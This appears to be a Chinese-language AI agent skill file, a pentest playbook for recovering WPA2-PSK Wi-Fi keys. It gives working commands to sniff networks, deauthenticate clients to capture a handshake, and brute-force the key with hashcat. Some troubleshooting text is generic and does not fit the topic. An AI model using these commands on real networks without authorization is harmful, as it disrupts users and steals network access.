---
disable-model-invocation: true
name: hs-next-gen-wifi-wifi-wpa2-psk-recon
description: "无线：WPA2-PSK 密钥获取（侦察）｜无线：WPA2-PSK 密钥获取（侦察）｜无线与网络·侦察阶段｜WPA2-PSK 密钥获取 — 侦察手册"
metadata:
  tags: "无线,wpa2-psk,密钥获取,侦察,next-gen,wifi,wifi-wpa2-psk-recon,md,｜无线与网络·侦察阶段｜wpa2-psk,侦察手册"
  category: "next-gen"
---

# 无线：WPA2-PSK 密钥获取（侦察）

> 域：无线与网络 · 阶段：侦察 · 难度：入门
> 定位：WPA2-PSK 密钥获取 — 侦察手册

## 目标与场景
无线目标「WPA2-PSK 密钥获取」侦察。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
airodump-ng wlan0mon
aireplay-ng -0 5 -a AP_MAC wlan0mon  # deauth 抓握手
hashcat -m 22000 hs.hc22000 -a 3 ?d?d?d?d?d?d?d?d
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：wifi
- 用 skill_search 检索：wpa2-psk
